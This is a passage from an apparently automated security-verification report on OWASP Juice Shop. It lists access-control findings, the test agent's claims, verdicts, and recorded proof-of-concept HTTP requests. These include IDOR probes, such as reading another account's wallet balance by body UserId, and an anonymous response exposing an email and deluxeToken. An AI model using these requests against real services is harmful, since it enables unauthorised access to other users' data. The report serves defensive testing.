the agent said: "PUT /api/Hints/:id lacks ownership/role check, allowing account-2 to modify a hint created by account-1."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-088-poc.har` · [test details](#details-t-088)

<a id="t-124"></a>
#### 🟦 T-124 · Review update lacks ownership check — routes/updateProductReviews.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-639 · access control | needs-attention | 2026-12-22 23:25 UTC | [F-124](../assessment/appsec-assessment-juice-shop-standard.html#t-124) |

Runtime test: no result. Agent's assessment: The access-control proof requires an evidenced preparation route for account-1 to create its own review before testing the ownership-less PATCH update.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/products/reviews` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The access-control proof requires an evidenced preparation route for account-1 to create its own review before testing the ownership-less PATCH update.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/reviews

the agent said: "Any logged-in user can update another user's review message via PATCH /rest/products/reviews since it filters only by body id with no ownership check."
```

</details>

Cross-run key `routes/updateproductreviews.ts|CWE-639` · [test details](#details-t-124)

<a id="t-130"></a>
#### 🟦 T-130 · Review creation has no authentication and trusts author — server.ts:671

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-862 · access control | not-reviewed | 2026-12-22 23:36 UTC | [F-130](../assessment/appsec-assessment-juice-shop-standard.html#t-130) |

Runtime test: no result. Agent stuck: the Verifier refused its steps repeatedly, the last a request the Verifier refused. A new run may get further.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 1 | `GET /rest/products` | anonymous | 500, 2428 bytes |
| 2 | `GET /api/Products/1` | anonymous | 200, 481 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/products/:id/reviews` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 2 HTTP responses. Request entries without a recorded response: 4.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent stuck: the Verifier refused its steps repeatedly, the last a request the Verifier refused.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/:id/reviews

the agent said: "An anonymous (no-role) request can PUT a review to /rest/products/:id/reviews naming an arbitrary forged author; the review is stored with that author and readable via GET /rest/products/:id/reviews, proving no auth guard and unchecked author trust."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-130-81a64b7cb8383b94-poc.har` · [test details](#details-t-130)

<a id="t-125"></a>
#### 🟦 T-125 · Any authenticated user can list all users and complaints — server.ts:393

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-639 · access control | not-reviewed | 2026-12-22 23:39 UTC | [F-125](../assessment/appsec-assessment-juice-shop-standard.html#t-125) |

Runtime test: no result. Not possible: the input is the Authorization header, and the Verifier sends no custom headers.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Not possible: the input is the Authorization header, and the Verifier sends no custom headers.

Cross-run key `server.ts|CWE-639` · [test details](#details-t-125)

<a id="t-012"></a>
#### 🟨 T-012 · Insecure Direct Object Reference

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🔴 Critical, unchanged | CWE-639 · access control | needs-attention | 2026-12-22 22:41 UTC | [F-012](../assessment/appsec-assessment-juice-shop-standard.html#t-012) |

**Why not confirmed:** No proof: the agent's negative verdict failed the proof check: step 6 precedes the plan in step 8 that governs the cited steps; cite a reference plus a fresh test attempt of one experiment, sent after its plan: steps 3-4, 6, 9-11.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| 4 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| **6** | `GET /rest/wallet/balance` | account-1 | 200, 31 bytes |
| **9** | `GET /rest/wallet/balance` | anonymous | 401, 83 bytes |
| **10** | `GET /rest/wallet/balance` | account-1 | 200, 31 bytes |
| **11** | `GET /rest/wallet/balance` | account-2 | 200, 29 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-012-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 6** (owner reads its record) · `GET /rest/wallet/balance` as account-1 → 200, 31 bytes

```http
GET /rest/wallet/balance HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"UserId":2}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":100}
```

**Normal request · step 10** (owner reads its record) · `GET /rest/wallet/balance` as account-1 → 200, 31 bytes

```http
GET /rest/wallet/balance HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"UserId":3}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":100}
```

**Attack · step 11** (another account reads the owner's record) · `GET /rest/wallet/balance` as account-2 → 200, 29 bytes

```text
Compared with the normal request in step 6: same status 200; 1 of 2 JSON values differ, e.g. /data: 100 → 0.
```

```http
GET /rest/wallet/balance HTTP/1.1
authorization: ⟦[identity account-2]⟧
content-type: application/json

{"UserId":3}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":0}
```

**Control · step 9** (without login) · `GET /rest/wallet/balance` as anonymous → 401, 83 bytes

```http
GET /rest/wallet/balance HTTP/1.1
content-type: application/json

{"UserId":2}

HTTP/1.1 401 Unauthorized
content-type: application/json; charset=utf-8

{"status":"error","message":"Cannot read properties of undefined (reading 'data')"}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/wallet/balance` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 6 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's negative verdict failed the proof check: step 6 precedes the plan in step 8 that governs the cited steps; cite a reference plus a fresh test attempt of one experiment, sent after its plan: steps 3-4, 6, 9-11.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/wallet/balance

the agent said: "GET /rest/wallet/balance trusts req.body.UserId instead of session identity, letting account-1 read account-2's wallet balance by supplying UserId=3 in the request body."
```

</details>

Cross-run key `routes/wallet.ts|CWE-639` · files: `evidence/T-012-poc.har` · [test details](#details-t-012)

<a id="t-044"></a>
#### 🟨 T-044 · Unauthenticated memories listing joins full user records — routes/memory.ts:24

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-200 · access control | needs-attention | 2026-12-22 22:46 UTC | [F-044](../assessment/appsec-assessment-juice-shop-standard.html#t-044) |

**What the test showed:** Exposure of sensitive information not confirmed, although without a login, GET /rest/memories returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 2, identical as compared in code (step 3).
- ✓ **Control:** random path next to it, without login: 500 (step 4), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-044; no rule was declared for the request.

Inconclusive: the access is shown, but the verdict is not a confirmation.

**Why not confirmed:** Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/memories` | account-1 | 200, 6183 bytes |
| **3** | `GET /rest/memories` | anonymous | 200, 6183 bytes |
| **4** | `GET /rest/vrf3084226c036057ee` | anonymous | 500, 2450 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-044-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An anonymous, unauthenticated GET to /rest/memories returns the same data as a logged-in account, including each memory's joined User object with email, password, deluxeToken, lastLoginIp and totpSecret fields exposed with no attribute restriction. A random neighboring path without credentials fails (500), showing the memories endpoint specifically leaks this data rather than being a generic publ…
```

**Normal request · step 2** · `GET /rest/memories` as account-1 → 200, 6183 bytes

```text
Test agent: Signed-in account-1 fetches /rest/memories (200, same length as anonymous answer; body withheld in record).
```

```http
GET /rest/memories HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 3** · `GET /rest/memories` as anonymous → 200, 6183 bytes

```text
Test agent: Unauthenticated request to /rest/memories returns 200 with full joined User record per memory.
⟦"email":"bjoern@owasp.org"⟧: user email exposed to anonymous caller
⟦"deluxeToken":"efe2f1599e2d93440d5243a1ffaf5a413b70cf3ac97156bd6fab9b5ddfcbe0e4"⟧: sensitive token exposed to anonymous caller
```

```http
GET /rest/memories HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"UserId":13,"id":1,"caption":"😼 #zatschi #whoneedsfourlegs","imagePath":"assets/public/images/uploads/ᓚᘏᗢ-#zatschi-#whoneedsfourlegs-1572600969477.jpg","createdAt":"2026-12-22T21:42:04.647Z","updatedAt":"2026-12-22T21:42:04.647Z","User":{"id":13,"username":"",⟦"email":"bjoern@owasp.org"⟧,"password":"[credential withheld]","role":"deluxe",⟦"deluxeToken":"efe2f1599e2d93440d5243a1ffaf5a413b70cf3ac97156bd6fab9b5ddfcbe0e4"⟧,"lastLoginIp":"","profileImage":"assets/public/images/uploads/13.jpg","totpSecret":"","isActive":true,"createdAt":"2026-12-22T21:42:04.326Z","updatedAt"
```

**Control · step 4** · `GET /rest/vrf3084226c036057ee` as anonymous → 500, 2450 bytes

```text
Test agent: Unauthenticated request to a random neighboring path returns 500, showing anonymous access is not generically successfu…
```

```http
GET /rest/vrf3084226c036057ee HTTP/1.1

HTTP/1.1 500 Internal Server Error

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/memories` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/memories
Responses  crafted 200, 6183 B · 500, 2450 B

the agent said: "GET /rest/memories should require authentication; an unauthenticated caller should not get the same data as a signed-in account."
```

</details>

Cross-run key `routes/memory.ts|CWE-200` · files: `evidence/T-044-exchanges.json`, `evidence/T-044-poc.har` · [test details](#details-t-044)

<a id="t-063"></a>
#### 🟨 T-063 · Basket checkout lacks ownership check, IDOR on POST — server.ts:641

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-639 · access control | clear | 2026-12-22 22:56 UTC | [F-063](../assessment/appsec-assessment-juice-shop-standard.html#t-063) |

**Why not confirmed:** Agent's assessment: The write-proof protocol requires the owner to create a record that stores the finding's marker in a text field returned by the GET read (/rest/basket/:id), then have another account send the checkout change against that basket id with sec….

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id/checkout` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The write-proof protocol requires the owner to create a record that stores the finding's marker in a text field returned by the GET read (/rest/basket/:id), then have another account send the checkout change against tha….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id/checkout

the agent said: "Checkout endpoint lacks ownership check; account-2 posting account-1's basket id can trigger checkout/order placement affecting account-1's basket, though account-1 is its owner."
```

</details>

Cross-run key `server.ts|CWE-639` · [test details](#details-t-063)

<a id="t-066"></a>
#### 🟨 T-066 · Sensitive Routes Registered Without Authentication Middleware

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-862 · access control | needs-attention | 2026-12-22 22:58 UTC | [F-066](../assessment/appsec-assessment-juice-shop-standard.html#t-066) |

**Why not confirmed:** No proof: the agent's confirmation failed the proof check: a confirmed verdict must cite at least two steps in proof_steps.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **10** | `POST /profile/image/url` | anonymous | 302, 30 bytes |
| 11 | `GET /profile` | anonymous | 500, 1041 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-066-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out mark 1, which is not in the answer shown of step 10.

```text
Test agent's account: An attacker with no session or credentials sent POST /profile/image/url and the server accepted it (HTTP 302 redirect to /profile), showing the route lacks any authentication middleware and processes the state-changing profile-image-url operation for anonymous callers.
```

**Attack · step 10** · `POST /profile/image/url` as anonymous → 302, 30 bytes

```text
Test agent: Unauthenticated POST to /profile/image/url with a benign .invalid URL
```

```http
POST /profile/image/url HTTP/1.1

{"url":"https://example.invalid/vrf277e2e78.jpg"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 2 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's confirmation failed the proof check: a confirmed verdict must cite at least two steps in proof_steps.

Cross-run key `server.ts|CWE-862` · files: `evidence/T-066-poc.har` · [test details](#details-t-066)

<a id="t-070"></a>
#### 🟨 T-070 · Passkey registration overwrites another user's — routes/passkey.ts:142

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-863 · access control | clear | 2026-12-22 23:00 UTC | [F-070](../assessment/appsec-assessment-juice-shop-standard.html#t-070) |

**Why not confirmed:** Agent's assessment: The finding requires forging a WebAuthn attestation response with a credentialID chosen to match an existing victim credential, which requires a custom authenticator capable of producing a valid signed attestation for an attacker-chosen cr….

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The finding requires forging a WebAuthn attestation response with a credentialID chosen to match an existing victim credential, which requires a custom authenticator capable of producing a valid signed attestation for a….

Cross-run key `routes/passkey.ts|CWE-863` · [test details](#details-t-070)

<a id="t-045"></a>
#### 🟨 T-045 · Encryption key files served without authentication — routes/keyServer.ts:14

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-552 · access control | needs-attention | 2026-12-22 23:02 UTC | [F-045](../assessment/appsec-assessment-juice-shop-standard.html#t-045) |

**What the test showed:** Files accessible to outsiders not confirmed, although without a login, GET /encryptionkeys/jwt.pub returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 3, identical as compared in code (step 4).
- ✓ **Control:** random path next to it, without login: 404 (step 5), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-045; no rule was declared for the request.

Inconclusive: the access is shown, but the verdict is not a confirmation.

**Why not confirmed:** Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `GET /encryptionkeys/jwt.pub` | account-1 | 200, 248 bytes |
| **4** | `GET /encryptionkeys/jwt.pub` | anonymous | 200, 248 bytes |
| **5** | `GET /encryptionkeys/vrf25175810a03eff7c` | anonymous | 404, 1074 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-045-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: The key-serving endpoint returns the same 200 response for an authenticated account and for a request sent with no credentials at all, while a non-existent adjacent filename correctly 404s. This shows the encryption key file is downloadable by anyone, without any session or account, confirming the unauthenticated key-file disclosure.
```

**Normal request · step 3** · `GET /encryptionkeys/jwt.pub` as account-1 → 200, 248 bytes

```text
Test agent: Signed-in account requests the key file and receives it (200 OK).
```

```http
GET /encryptionkeys/jwt.pub HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 4** · `GET /encryptionkeys/jwt.pub` as anonymous → 200, 248 bytes

```text
Test agent: Same key file requested with no credentials at all still returns 200 OK, identical to the authenticated response.
```

```http
GET /encryptionkeys/jwt.pub HTTP/1.1

HTTP/1.1 200 OK

[binary body]
```

**Control · step 5** · `GET /encryptionkeys/vrf25175810a03eff7c` as anonymous → 404, 1074 bytes

```text
Test agent: A random, non-existent filename at the same path returns 404, showing the server differentiates real files and that the…
```

```http
GET /encryptionkeys/vrf25175810a03eff7c HTTP/1.1

HTTP/1.1 404 Not Found

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/encryptionkeys/jwt.pub` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /encryptionkeys/jwt.pub
Responses  crafted 200, 248 B · 404, 1074 B

the agent said: "Encryption key files are served without requiring authentication; a signed-in account and an unauthenticated request should get identical access to the key file, while a random adjacent path should not."
```

</details>

Cross-run key `routes/keyserver.ts|CWE-552` · files: `evidence/T-045-exchanges.json`, `evidence/T-045-poc.har` · [test details](#details-t-045)

<a id="t-104"></a>
#### 🟨 T-104 · JSONP endpoint exposes authenticated user data — routes/currentUser.ts:58

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-200 · access control | clear | 2026-12-22 23:04 UTC | [F-104](../assessment/appsec-assessment-juice-shop-standard.html#t-104) |

**Why not confirmed:** No proof: the test ran, but the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| **3** | `GET /rest/user/whoami` | anonymous | 200, 11 bytes |
| **4** | `GET /rest/user/vrfca3555a3dce0d8a8` | anonymous | 500, 2460 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-104-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept.

```text
Test agent's account: Testing whether GET /rest/user/whoami leaks authenticated user data to unauthenticated callers (the mechanism a malicious page's JSONP script-tag load would exploit). The unauthenticated response was a near-empty object, not matching the authenticated account's data, so the required cross-identity-contrast proof (identical answer without credentials) does not hold. A random neighboring path also …
```

**Normal request · step 2** · `GET /rest/user/whoami` as account-1 → 200, 118 bytes

```text
Test agent: Authenticated account-1 request to whoami
```

```http
GET /rest/user/whoami HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 3** · `GET /rest/user/whoami` as anonymous → 200, 11 bytes

```text
Test agent: Unauthenticated request to whoami
```

```http
GET /rest/user/whoami HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"user":{}}
```

**Control · step 4** · `GET /rest/user/vrfca3555a3dce0d8a8` as anonymous → 500, 2460 bytes

```text
Test agent: Unauthenticated request to a random neighboring path
```

```http
GET /rest/user/vrfca3555a3dce0d8a8 HTTP/1.1

HTTP/1.1 500 Internal Server Error

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/user/whoami` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses. Request entries without a recorded response: 1.
- **Result** — the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it.
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a ….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/user/whoami
Responses  crafted 200, 118 B · 200, 11 B · 500, 2460 B

the agent said: "whoami requires authentication cookie; without credentials it should not return the same account data"

experiment check: the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it
```

</details>

Cross-run key `routes/currentuser.ts|CWE-200` · files: `evidence/T-104-poc.har` · [test details](#details-t-104)

<a id="t-121"></a>
#### 🟨 T-121 · Complaint list readable by any logged-in user — server.ts:411

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-285 · access control | needs-attention | 2026-12-22 23:11 UTC | [F-121](../assessment/appsec-assessment-juice-shop-standard.html#t-121) |

**What the test showed:** Improper authorization not confirmed, although account-1 gets the same answer from GET /api/Complaints as the privileged account admin-1.

- ✓ **Access shown:** account-1 got the answer of step 3, identical as compared in code (step 4).
- ✓ **Control:** without login: 401 (step 6), so the resource is not open to everyone.
- ✓ **Rule:** Only a privileged account may use the function. Source: assumed by the Verifier for finding T-121; no rule was declared for the request.

Inconclusive: the access is shown, but the verdict is not a confirmation.

**Why not confirmed:** Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `GET /api/Complaints` | admin-1 | 200, 219 bytes |
| **4** | `GET /api/Complaints` | account-1 | 200, 219 bytes |
| **5** | `GET /api/Complaints` | account-2 | 200, 219 bytes |
| **6** | `GET /api/Complaints` | anonymous | 401, 972 bytes |
| **7** | `GET /api/vrf3765774b5a42d6d9` | anonymous | 500, 2448 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-121-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 3, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 5, whose answer is withheld or not kept; the excerpt of step 6, which is not an exact quote from its recorded answer; the excerpt of step 7, whose answer is withheld or not kept.

```text
Test agent's account: Any authenticated user (normal account-1, account-2, or admin-1) receives an identical 200 OK response from GET /api/Complaints, while an unauthenticated request is rejected with 401 and an unrelated path returns 500. This shows the endpoint applies no per-user scoping: it returns the same data to every logged-in identity irrespective of role or ownership.
```

**Normal request · step 3** · `GET /api/Complaints` as admin-1 → 200, 219 bytes

```text
Test agent: Admin-1 requests the complaint list
```

```http
GET /api/Complaints HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 4** · `GET /api/Complaints` as account-1 → 200, 219 bytes

```text
Test agent: Account-1 (normal user) requests the same endpoint
```

```http
GET /api/Complaints HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 5** · `GET /api/Complaints` as account-2 → 200, 219 bytes

```text
Test agent: Account-2 (different normal user) requests the same endpoint
```

```http
GET /api/Complaints HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Control · step 6** · `GET /api/Complaints` as anonymous → 401, 972 bytes

```text
Test agent: Unauthenticated request to the same endpoint is rejected
```

```http
GET /api/Complaints HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8
```

**Control · step 7** · `GET /api/vrf3765774b5a42d6d9` as anonymous → 500, 2448 bytes

```text
Test agent: Unrelated random path control request
```

```http
GET /api/vrf3765774b5a42d6d9 HTTP/1.1

HTTP/1.1 500 Internal Server Error

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Complaints` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Complaints
Responses  crafted 200, 219 B · 401, 972 B · 500, 2448 B

the agent said: "GET /api/Complaints is guarded only by isAuthorized with no per-user scoping, so any logged-in user sees all complaints including other users'"
```

</details>

Cross-run key `server.ts|CWE-285` · files: `evidence/T-121-exchanges.json`, `evidence/T-121-poc.har` · [test details](#details-t-121)

<a id="t-087"></a>
#### 🟨 T-087 · Feedback creation trusts a body-supplied UserId — server.ts:432

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, confidence unavailable | 🟡 Medium, unchanged | CWE-639 · access control | not-reviewed | 2026-12-22 23:19 UTC | [F-087](../assessment/appsec-assessment-juice-shop-standard.html#t-087) |

**Why not confirmed:** Agent stuck: the Verifier refused its steps repeatedly, the last a request this finding may not send. A new run may get further.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent stuck: the Verifier refused its steps repeatedly, the last a request this finding may not send.

Cross-run key `server.ts|CWE-639` · [test details](#details-t-087)

<a id="t-111"></a>
#### 🟨 T-111 · Data export orders matched by masked e-mail — routes/dataExport.ts:33

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-639 · access control | clear | 2026-12-22 23:23 UTC | [F-111](../assessment/appsec-assessment-juice-shop-standard.html#t-111) |

**Why not confirmed:** Agent's assessment: Source confirms orders are matched by vowel-masked email (routes/dataExport.ts:33, order.ts:164) rather than exact email, which is a plausible CWE-639 collision risk.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| 3 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 2 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: Source confirms orders are matched by vowel-masked email (routes/dataExport.ts:33, order.ts:164) rather than exact email, which is a plausible CWE-639 collision risk.

Cross-run key `routes/dataexport.ts|CWE-639` · files: `evidence/T-111-poc.har` · [test details](#details-t-111)

<a id="t-126"></a>
#### 🟨 T-126 · Privacy request owner taken from request body — server.ts:474

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-639 · access control | clear | 2026-12-22 23:27 UTC | [F-126](../assessment/appsec-assessment-juice-shop-standard.html#t-126) |

